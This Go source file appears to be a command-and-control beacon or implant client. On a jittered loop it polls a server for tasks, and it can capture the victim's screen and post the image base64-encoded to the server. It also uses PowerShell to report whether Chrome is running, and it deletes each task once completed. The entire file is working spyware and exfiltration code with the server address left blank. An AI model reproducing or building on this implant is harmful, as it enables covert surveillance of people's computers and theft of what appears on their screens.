package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"image/png"
	"log"
	"math/rand"
	"net/http"
	"os/exec"
	"time"

	screenshot "github.com/kbinani/screenshot"
)

const (
	serverAddr = ""
)

type Task struct {
	ID   int    `json:"id"`
	Name string `json:"name"`
}

type Response []Task

type TaskResult struct {
	TaskID int    `json:"task_id"`
	Name   string `json:"name"`
	Result string `json:"result"`
}

func getRandomInterval(min, max int) time.Duration {
	return time.Duration(min + rand.Intn(max-min))
}

func fetchTasks() (Response, error) {
	resp, err := http.Get(serverAddr + "/tasks")
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	var tasks Response
	if err := json.NewDecoder(resp.Body).Decode(&tasks); err != nil {
		return nil, err
	}
	return tasks, nil
}

func deleteTask(id int) error {
	req, err := http.NewRequest("DELETE", fmt.Sprintf("%s/tasks/%d", serverAddr, id), nil)
	if err != nil {
		return err
	}
	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("failed to delete task, status code: %d", resp.StatusCode)
	}
	return nil
}

func sendTaskResult(taskResult TaskResult) error {
	data, err := json.Marshal(taskResult)
	if err != nil {
		return err
	}
	resp, err := http.Post(serverAddr+"/history", "application/json", bytes.NewBuffer(data))
	if err != nil {
		return err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("failed to send task result, status code: %d", resp.StatusCode)
	}
	return nil
}

func takeScreenshot() ([]byte, error) {
	bounds := screenshot.GetDisplayBounds(0)

	img, err := screenshot.CaptureRect(bounds)
	if err != nil {
		return nil, fmt.Errorf("error capturing screenshot: %v", err)
	}

	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		return nil, fmt.Errorf("error encoding screenshot: %v", err)
	}

	return buf.Bytes(), nil
}

func isChromeRunning() (bool, error) {
	cmd := exec.Command("powershell", "Get-Process chrome -ErrorAction SilentlyContinue")
	output, err := cmd.CombinedOutput()
	if err != nil {
		return false, err
	}
	return len(output) > 0, nil
}

func handleTask(task Task) {
	if task.Name == "PING" {
		result := TaskResult{
			TaskID: task.ID,
			Name:   task.Name,
			Result: "PONG",
		}

		if err := sendTaskResult(result); err != nil {
			log.Printf("Error sending task result: %v\n", err)
		}

		if err := deleteTask(task.ID); err != nil {
			log.Printf("Error deleting task: %v\n", err)
		} else {
			log.Printf("Task %d completed and deleted successfully.\n", task.ID)
		}
	} else if task.Name == "SCREENSHOT" {
		imgData, err := takeScreenshot()
		if err != nil {
			log.Printf("Error taking screenshot: %v\n", err)
			return
		}

		result := TaskResult{
			TaskID: task.ID,
			Name:   task.Name,
			Result: base64.StdEncoding.EncodeToString(imgData),
		}

		if err := sendTaskResult(result); err != nil {
			log.Printf("Error sending task result: %v\n", err)
		}

		if err := deleteTask(task.ID); err != nil {
			log.Printf("Error deleting task: %v\n", err)
		} else {
			log.Printf("Screenshot task %d completed and deleted successfully.\n", task.ID)
		}
	} else if task.Name == "CHECK_IS_CHROME_RUNNING" {
		isRunning, err := isChromeRunning()
		if err != nil {
			log.Printf("Error checking if Chrome is running: %v\n", err)
			return
		}

		result := TaskResult{
			TaskID: task.ID,
			Name:   task.Name,
			Result: fmt.Sprintf("Chrome running: %v", isRunning),
		}

		if err := sendTaskResult(result); err != nil {
			log.Printf("Error sending task result: %v\n", err)
		}

		if err := deleteTask(task.ID); err != nil {
			log.Printf("Error deleting task: %v\n", err)
		} else {
			log.Printf("Chrome check task %d completed and deleted successfully.\n", task.ID)
		}
	}
}

func main() {
	rand.Seed(time.Now().UnixNano())

	for {
		tasks, err := fetchTasks()
		if err != nil {
			log.Printf("Error fetching tasks: %v\n", err)
		} else {
			log.Printf("Tasks fetched: %v\n", tasks)

			for _, task := range tasks {
				handleTask(task)
			}
		}

		time.Sleep(getRandomInterval(5, 30))
	}
}
